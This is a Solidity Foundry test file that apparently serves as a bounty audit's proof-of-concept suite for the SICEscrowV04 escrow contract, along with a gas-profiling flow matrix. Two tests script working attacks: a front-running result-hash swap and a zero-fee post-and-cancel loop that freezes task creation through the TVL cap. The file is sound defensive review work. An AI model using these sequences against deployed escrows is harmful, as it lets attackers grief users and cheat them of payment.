// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC1271} from "@openzeppelin/contracts/interfaces/IERC1271.sol";
import {ECDSA} from "@openzeppelin/contracts/utils/cryptography/ECDSA.sol";
import {MockUSDC} from "../src/MockUSDC.sol";
import {SICEscrowV04} from "../contracts/SICEscrowV04.sol";

/// @notice Test USDC supporting address blocklisting to simulate Circle USDC compliance blocks.
contract MockBlocklistUSDC is ERC20 {
    mapping(address account => bool blocked) public blocked;

    constructor() ERC20("Blocklist Test USDC", "bUSDC") {}

    function decimals() public pure override returns (uint8) {
        return 6;
    }

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

    function setBlocked(address account, bool next) external {
        blocked[account] = next;
    }

    function _update(address from, address to, uint256 value) internal override {
        if (to != address(0) && blocked[to]) revert("USDC: recipient blocklisted");
        super._update(from, to, value);
    }
}

/// @notice Minimal EIP-1271 smart contract wallet owned by an EOA signer.
contract MockERC1271Wallet is IERC1271 {
    bytes4 internal constant MAGICVALUE = 0x1626ba7e;
    address public immutable owner;

    constructor(address owner_) {
        owner = owner_;
    }

    function isValidSignature(bytes32 hash, bytes memory signature) external view override returns (bytes4) {
        return ECDSA.recover(hash, signature) == owner ? MAGICVALUE : bytes4(0xffffffff);
    }

    function submitResult(SICEscrowV04 escrow, uint256 taskId, bytes32 resultHash) external {
        escrow.submitResult(taskId, resultHash);
    }

    function pullClaim(SICEscrowV04 escrow, address to, uint256 amount) external {
        escrow.claim(to, amount);
    }
}

/// @title SICEscrowV04ReviewPoC
/// @notice Reproducible PoC tests and full-flow gas matrix for Bounty W1-3 (Issue #26) against SICEscrowV04.
contract SICEscrowV04ReviewPoC is Test {
    uint64 internal constant REVIEW_WINDOW = 3 days;
    uint256 internal constant WORKER_KEY = 0xB0B01;
    uint256 internal constant SMART_OWNER_KEY = 0xC0DE1;

    MockUSDC internal usdc;
    SICEscrowV04 internal escrow;
    address internal poster;
    address internal worker;
    address internal worker2;
    address internal treasury;
    address internal defaultArbiter;
    address internal taskArbiter;

    function setUp() public {
        usdc = new MockUSDC();
        poster = makeAddr("poster");
        worker = vm.addr(WORKER_KEY);
        worker2 = makeAddr("worker2");
        treasury = makeAddr("treasury");
        defaultArbiter = makeAddr("defaultArbiter");
        taskArbiter = makeAddr("taskArbiter");

        escrow = new SICEscrowV04(address(usdc), treasury, defaultArbiter, 50, REVIEW_WINDOW, false);
        usdc.mint(poster, 5_000e6);
        vm.prank(poster);
        usdc.approve(address(escrow), type(uint256).max);
    }

    /// @notice F-01 (High): `selectSubmission` does not bind `expectedResultHash`, allowing front-running replacement.
    function test_poc_high_selectSubmissionFrontRunSwapsResultHash() public {
        uint256 reward = 15e6;
        uint64 deadline = uint64(block.timestamp + 7 days);
        bytes32 specHash = keccak256("W1-3 spec");
        bytes32 goodHash = keccak256("complete verified audit report");
        bytes32 garbageHash = keccak256("empty-or-spam-replacement");

        vm.prank(poster);
        uint256 taskId = escrow.postBounty(reward, deadline, specHash, address(0));

        // 1. Worker submits legitimate proposal hash observed by poster.
        vm.prank(worker);
        escrow.submitProposal(taskId, goodHash);
        assertEq(escrow.proposals(taskId, worker), goodHash);

        // 2. Worker front-runs poster's `selectSubmission(taskId, worker)` with a garbage hash.
        vm.prank(worker);
        escrow.submitProposal(taskId, garbageHash);

        // 3. Poster's selection succeeds without checking expectedResultHash and locks garbageHash as Submitted.
        vm.prank(poster);
        escrow.selectSubmission(taskId, worker);

        SICEscrowV04.Task memory task = escrow.getTask(taskId);
        assertEq(uint8(task.status), uint8(SICEscrowV04.Status.Submitted));
        assertEq(task.worker, worker);
        assertEq(task.resultHash, garbageHash);
        assertTrue(task.resultHash != goodHash);
    }

    /// @notice F-02 (High): Counting `claimableTotal` against `ABSOLUTE_MAX_TVL` lets a zero-fee griefer freeze new tasks.
    function test_poc_high_unclaimedCreditsPermanentTvlCapDoS() public {
        address attacker = makeAddr("attacker");
        usdc.mint(attacker, 1_000e6);
        vm.prank(attacker);
        usdc.approve(address(escrow), type(uint256).max);

        uint64 deadline = uint64(block.timestamp + 1 hours);
        bytes32 specHash = keccak256("grief");

        // Attacker posts 10x 100 USDC tasks and immediately cancels them at 0 fee, moving 1,000 USDC into claimableTotal.
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 10; i++) {
            uint256 id = escrow.postTask(100e6, deadline, specHash, address(0));
            escrow.cancelTask(id);
        }
        vm.stopPrank();

        assertEq(escrow.totalEscrowed(), 0);
        assertEq(escrow.claimableTotal(), 1_000e6);
        assertEq(escrow.claimable(attacker), 1_000e6);

        // Honest poster is blocked on all three task-creation paths for even 1 raw unit (0.000001 USDC).
        vm.startPrank(poster);
        vm.expectRevert(abi.encodeWithSelector(SICEscrowV04.AmountExceedsTvlCap.selector, 1_000e6 + 1, 1_000e6));
        escrow.postTask(1, deadline, keccak256("honest"), address(0));

        vm.expectRevert(abi.encodeWithSelector(SICEscrowV04.AmountExceedsTvlCap.selector, 1_000e6 + 1, 1_000e6));
        escrow.postAndAssign(1, deadline, keccak256("honest"), worker, address(0));

        vm.expectRevert(abi.encodeWithSelector(SICEscrowV04.AmountExceedsTvlCap.selector, 1_000e6 + 1, 1_000e6));
        escrow.postBounty(1, deadline, keccak256("honest"), address(0));
        vm.stopPrank();

        // Owner cannot raise maxTotalEscrowed above ABSOLUTE_MAX_TVL (1,000e6) or sweep unclaimed credits.
        vm.expectRevert(abi.encodeWithSelector(SICEscrowV04.TvlCapOutOfRange.selector, 1_001e6, 1_000e6));
        escrow.setMaxTotalEscrowed(1_001e6);
    }

    /// @notice F-03 (Medium): `selectSubmission` enforces `block.timestamp <= deadline`, leaving zero post-deadline review window.
    function test_poc_medium_selectSubmissionDeadlineTrap() public {
        uint64 deadline = uint64(block.timestamp + 1 days);
        vm.prank(poster);
        uint256 taskId = escrow.postBounty(10e6, deadline, keccak256("spec"), address(0));

        // Worker submits a valid proposal just before the deadline.
        vm.warp(deadline - 1);
        vm.prank(worker);
        escrow.submitProposal(taskId, keccak256("valid late submission"));

        // 2 seconds later, deadline has elapsed; poster cannot select the valid submission.
        vm.warp(deadline + 1);
        vm.prank(poster);
        vm.expectRevert(SICEscrowV04.DeadlinePassed.selector);
        escrow.selectSubmission(taskId, worker);
    }

    /// @notice F-04 (Medium): `claimFor` only supports EOA `ECDSA.recover`, rejecting EIP-1271 smart contract wallets.
    function test_poc_medium_claimForRejectsEip1271SmartWallet() public {
        MockBlocklistUSDC token = new MockBlocklistUSDC();
        SICEscrowV04 boxed = new SICEscrowV04(address(token), treasury, defaultArbiter, 50, REVIEW_WINDOW, false);
        token.mint(poster, 20e6);
        vm.prank(poster);
        token.approve(address(boxed), type(uint256).max);

        address smartOwner = vm.addr(SMART_OWNER_KEY);
        MockERC1271Wallet smartWorker = new MockERC1271Wallet(smartOwner);

        vm.prank(poster);
        uint256 taskId = boxed.postAndAssign(
            20e6, uint64(block.timestamp + 7 days), keccak256("spec"), address(smartWorker), address(0)
        );
        smartWorker.submitResult(boxed, taskId, keccak256("done"));

        // Smart wallet address gets blocklisted on USDC; finalizeTask still succeeds via pull credit.
        token.setBlocked(address(smartWorker), true);
        vm.warp(block.timestamp + REVIEW_WINDOW);
        boxed.finalizeTask(taskId);
        assertEq(boxed.claimable(address(smartWorker)), 19_900_000);

        address alternate = makeAddr("smartAlternate");
        uint64 expiry = uint64(block.timestamp + 1 hours);
        bytes32 digest = boxed.claimDigest(address(smartWorker), alternate, 19_900_000, expiry);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SMART_OWNER_KEY, digest);
        bytes memory ownerSig = abi.encodePacked(r, s, v);

        // Sanity: EIP-1271 contract itself validates the owner's signature.
        assertEq(smartWorker.isValidSignature(digest, ownerSig), bytes4(0x1626ba7e));

        // Relayer `claimFor` rejects smart wallet because ECDSA.recover returns smartOwner != address(smartWorker).
        vm.expectRevert(SICEscrowV04.BadClaimSignature.selector);
        boxed.claimFor(address(smartWorker), alternate, 19_900_000, expiry, ownerSig);

        // Direct `claim` from the smart wallet to an alternate address still works.
        smartWorker.pullClaim(boxed, alternate, 19_900_000);
        assertEq(token.balanceOf(alternate), 19_900_000);
    }

    /// @notice F-05 (Low / Design Gap): `paymentChallenge` returns resolved `arbiter`, diverging from v0.4 design doc example.
    function test_poc_low_paymentChallengeReturnsResolvedArbiterVsDesignDoc() public {
        vm.prank(poster);
        uint256 taskId = escrow.postBounty(2e6, uint64(block.timestamp + 1 days), keccak256("spec"), address(0));

        SICEscrowV04.Challenge memory ch = escrow.paymentChallenge(taskId);
        // Design doc section (e) documents arbiter == 0x000...000 when using default deployment arbiter;
        // code resolves `_arbiterOf(task)` to the deployment arbiter.
        assertEq(ch.arbiter, defaultArbiter);
        assertTrue(ch.arbiter != address(0));
    }

    /// @notice F-06 (Low): `previewRelease` returns `(0, 0, 0)` once a task is settled because `task.amount` is zeroed.
    function test_poc_low_previewReleaseZerosAfterSettlement() public {
        vm.prank(poster);
        uint256 id = escrow.postAndAssign(10e6, uint64(block.timestamp + 7 days), keccak256("spec"), worker, address(0));

        (uint256 preNet, uint256 preFee, uint256 preRefund) = escrow.previewRelease(id);
        assertEq(preNet, 9_950_000);
        assertEq(preFee, 50_000);
        assertEq(preRefund, 0);

        vm.prank(worker);
        escrow.submitResult(id, keccak256("res"));
        vm.prank(poster);
        escrow.acceptTask(id);

        (uint256 postNet, uint256 postFee, uint256 postRefund) = escrow.previewRelease(id);
        assertEq(postNet, 0);
        assertEq(postFee, 0);
        assertEq(postRefund, 0);
    }

    /// @notice Full end-to-end v0.4 flow matrix exercising every lifecycle path for gas profiling.
    function test_fullV04FlowMatrixForGasReport() public {
        uint64 deadline = uint64(block.timestamp + 7 days);

        // Flow 1: Bounty -> 2 proposals -> selectSubmission -> acceptTask -> claim to alternate
        vm.prank(poster);
        uint256 bountyId = escrow.postBounty(10e6, deadline, keccak256("bounty-spec"), address(0));
        vm.prank(worker);
        escrow.submitProposal(bountyId, keccak256("p1"));
        vm.prank(worker2);
        escrow.submitProposal(bountyId, keccak256("p2"));
        vm.prank(poster);
        escrow.selectSubmission(bountyId, worker2);
        vm.prank(poster);
        escrow.acceptTask(bountyId);
        address worker2Alt = makeAddr("worker2Alt");
        vm.prank(worker2);
        escrow.claim(worker2Alt, 9_950_000);
        assertEq(usdc.balanceOf(worker2Alt), 9_950_000);

        // Flow 2: postTask -> claimTask -> submitResult -> finalizeTask -> gasless claimFor
        vm.prank(poster);
        uint256 openId = escrow.postTask(10e6, deadline, keccak256("open-spec"), address(0));
        vm.prank(worker);
        escrow.claimTask(openId);
        vm.prank(worker);
        escrow.submitResult(openId, keccak256("open-res"));
        vm.warp(block.timestamp + REVIEW_WINDOW);
        escrow.finalizeTask(openId);

        address workerAlt = makeAddr("workerAlt");
        uint64 expiry = uint64(block.timestamp + 1 hours);
        bytes32 digest = escrow.claimDigest(worker, workerAlt, 9_950_000, expiry);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(WORKER_KEY, digest);
        escrow.claimFor(worker, workerAlt, 9_950_000, expiry, abi.encodePacked(r, s, v));
        assertEq(usdc.balanceOf(workerAlt), 9_950_000);

        // Flow 3: postTask -> assignWorker -> deadline refundTask (no fee)
        uint64 shortDeadline = uint64(block.timestamp + 1 days);
        vm.prank(poster);
        uint256 refundId = escrow.postTask(5e6, shortDeadline, keccak256("refund-spec"), address(0));
        vm.prank(poster);
        escrow.assignWorker(refundId, worker);
        vm.warp(shortDeadline + 1);
        escrow.refundTask(refundId);
        assertEq(escrow.claimable(poster), 5e6);
        vm.prank(poster);
        escrow.claim(poster, 5e6);

        // Flow 4: postAndAssign with per-task arbiter -> disputeTask -> resolveDispute (60/40 split)
        uint64 dispDeadline = uint64(block.timestamp + 7 days);
        vm.prank(poster);
        uint256 dispId = escrow.postAndAssign(20e6, dispDeadline, keccak256("disp-spec"), worker, taskArbiter);
        assertEq(escrow.effectiveArbiter(dispId), taskArbiter);
        vm.prank(worker);
        escrow.submitResult(dispId, keccak256("disp-res"));
        vm.prank(poster);
        escrow.disputeTask(dispId, keccak256("partial delivery"));
        vm.prank(taskArbiter);
        escrow.resolveDispute(dispId, 6000);

        // Worker gross 12e6 -> fee 60_000, worker net 11_940_000, poster refund 8e6
        assertEq(escrow.claimable(worker), 11_940_000);
        assertEq(escrow.claimable(poster), 8_000_000);

        // Flow 5: Treasury pulls accumulated fees
        uint256 totalFees = escrow.claimable(treasury);
        assertEq(totalFees, 50_000 + 50_000 + 60_000);
        vm.prank(treasury);
        escrow.claim(treasury, totalFees);
        assertEq(escrow.claimableTotal(), 11_940_000 + 8_000_000);
    }
}
